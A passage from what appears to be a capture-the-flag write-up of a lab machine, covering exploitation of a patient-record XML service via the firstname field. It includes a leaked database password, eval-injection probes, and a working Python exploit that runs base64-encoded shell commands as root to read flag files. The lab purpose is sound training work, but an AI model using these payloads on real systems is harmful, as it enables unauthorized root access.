  <birth_date></birth_date>
  <gender></gender>
</patient>
```  

#### Successful Interaction  

Here is a fine tuned request:  

```python  
import urllib.request

url = "http://127.0.0.1:54321/addPatient"

payload = """<patient>
  <timestamp>20260222</timestamp>
  <sender_app>MIRTH</sender_app>
  <id>1337</id>
  <firstname>EVIL</firstname>
  <lastname>SAMIRLOUSSIF</lastname>
  <birth_date>30/01/2000</birth_date>
  <gender>M</gender>
</patient>"""

req = urllib.request.Request(url, data=payload.encode(), method="POST")
req.add_header("Content-Type", "text/plain") 

try:
    with urllib.request.urlopen(req) as f:
        print("Response:", f.read().decode())
except Exception as e:
    print("Error:", e)
```  

This succesfully returns a user creation:  

![xml](htb-interpreter-first-xml.png)  

As we already mentioned above, the conversion uses the `date_conversion()` function. This is our next target, let's see if it's vulnerable.  

### Finding the vulnerable fields to get RCE  

Let's see this function's content:  

```bash  
mirth@interpreter:/usr/local/mirthconnect$ mysql -u mirthdb -p'MirthPass123!' -e "USE mc_bdd_prod; SELECT * FROM CODE_TEMPLATE;"
```  

![template](htb-interpreter-function-template.png)

Which give us this `js` code:

```javascript  
function date_conversion(date) {
    \
    n
    if (date == null) {
        \
        n
        return & quot; & quot;;\
        n
    }\
    n\ n // Force to string\n    var d = String(date);\n\n    // Must be exactly 8 characters\n    if (d.length != 8) {\n        return &quot;&quot;;\n    }\n\n    // Must be all digits\n    if (!/^\\d{8}$/.test(d)) {\n        return &quot;&quot;;\n    }\n\n    // Expecting YYYYMMDD\n    var year = d.substr(0, 4);\n    var month = d.substr(4, 2);\n    var day = d.substr(6, 2);\n\n    return day + &quot;/&quot; + month + &quot;/&quot; + year;\n}
```  

This function is not vulnerable, so it's not our target. More like, the Date field isn't the target. 

> [!important]
>When you look at the Mirth Transformer steps for FIRSTNAME, LASTNAME, and ID, the mapping looks like this:
msg['PID']['PID.5']['PID.5.2'].toString()
>Here is what it does: It takes the HL7 data and converts it to a String with no sanitization.
>So, unlike the BIRTH_DATE field, which was wrapped in a `date_conversion()` function, these fields are passed as raw strings.
>The server response I received earlier followed a specific format `Patient [firstname] [lastname] ([gender]), [age] years old...`
> So the fact that the server creates a sentence and renders our input back, without actually sanitizing it correctly, is our go-to now.  

### SSTI  

#### Trial and Error: Command execution via SSTI

Now I'm targettig the  firstame field in the XML. Since this script is running as root. Let's try to exploit this `RCE` to execute system commands.

Here are the payloads wrappers I tested:  

- `{{7*7}}`
- `${}`
- `(())`

This script is running as root. Let's try to exploit this `RCE` to execute system commands.

Basically, they all returned Errors, but this hit the spot:  

- `{__import__('platform').popen('id').read()}`
  - Which returned `Response: [EVAL_ERROR] module 'platform' has no attribute 'popen'`.  
- `<firstname>{test}</firstname>`  
  - Which returned `Response: [EVAL_ERROR] name 'test' is not defined`
- `<firstname>{{test}}</firstname>`.  
  - Which returned `Response: [EVAL_ERROR] name 'test' is not defined`.  

![test injection](htb-interpreter-test-injection.png)  

> [!dangerous]+Findings
>So, the backend code is deprecating the first `{}` wrappers and then evaluating the code inside using `eval()` function. *This is our target*.

### SSTI to RCE: Root  Access

[Here is a workaround from Snyk's blog post:](https://snyk.io/blog/command-injection-python-prevention-examples/)  

- `{__import__("os").popen("id").read()}`.
  - Which returned `Response: Patient uid=0(root) gid=0(root) groups=0(root) SAMIRLOUSSIF (M), 26 years old, received from MIRTH at 20260222`  

![rce](htb-root-rce.png)

> [!success]+Rooted
>So we succesfully have RCE now, we can simply read both flags, no need for a reverse shell.  

```python  
import urllib.request
import base64

url = "http://127.0.0.1:54321/addPatient"

cmd = "cat /root/root.txt; cat /home/sedric/user.txt"
encoded_cmd = base64.b64encode(cmd.encode()).decode()

payload = f"""<patient>
  <timestamp>20260222</timestamp>
  <sender_app>MIRTH</sender_app>
  <id>1337</id>
  <firstname>{{__import__('os').popen(__import__('base64').b64decode('{encoded_cmd}').decode()).read()}}</firstname>
  <lastname>SAMIRLOUSSIF</lastname>
  <birth_date>30/01/2000</birth_date>
  <gender>M</gender>
</patient>"""

req = urllib.request.Request(url, data=payload.encode(), method="POST")
req.add_header("Content-Type", "text/plain")

try:
    with urllib.request.urlopen(req) as f:
        print("Response:", f.read().decode())
except Exception as e:
    print("Error:", e)
```  

Simply launching the script gives us both flags.  

![flag](htb-interpreter-flag.png)